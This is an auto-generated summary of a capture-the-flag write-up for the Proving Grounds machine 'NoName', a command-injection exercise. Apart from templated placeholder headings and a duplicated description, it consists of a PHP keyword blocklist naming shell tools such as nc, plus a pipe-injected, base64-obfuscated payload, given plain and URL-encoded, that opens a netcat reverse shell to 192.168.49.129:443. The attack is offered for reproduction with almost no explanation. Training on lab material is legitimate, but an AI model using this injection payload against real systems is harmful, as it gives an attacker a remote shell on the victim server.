# NoName

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3B67782588D44E9F`
> Repository: siunam321/CTF-Writeups
> Original path: Proving-Grounds-Play/NoName/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Proving-Grounds-Play/NoName/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `command_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

NoName may appear easy, but not everything is always straightforward. Only local.txt and proof.txt are valid flags. Author: Yash Saxena Released on: Jul 20, 2020 Difficulty: Intermediate Overall difficulty for me: Very Hard

## Concept

NoName may appear easy, but not everything is always straightforward. Only local.txt and proof.txt are valid flags. Author: Yash Saxena Released on: Jul 20, 2020 Difficulty: Intermediate Overall difficulty for me: Very Hard

## Objective

Reproduce the documented solution for NoName and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3

## Tools

gobuster, burpsuite, curl, netcat, socat, python, strings, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```php
$word=array(";","&&","/","bin","&"," &&","ls","nc","dir","pwd");
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
|echo "cm0gL3RtcC9mO21rZmlmbyAvdG1wL2Y7Y2F0IC90bXAvZnwvYmluL3NoIC1pIDI+JjF8bmMgMTkyLjE2OC40OS4xMjkgNDQzID4vdG1wL2YK" | base64 -d | bash
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
%7Cecho%20%22cm0gL3RtcC9mO21rZmlmbyAvdG1wL2Y7Y2F0IC90bXAvZnwvYmluL3NoIC1pIDI%2BJjF8bmMgMTkyLjE2OC40OS4xMjkgNDQzID4vdG1wL2YK%22%20%7C%20base64%20-d%20%7C%20bash
```

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Proving-Grounds-Play/NoName/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Proving-Grounds-Play/NoName/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
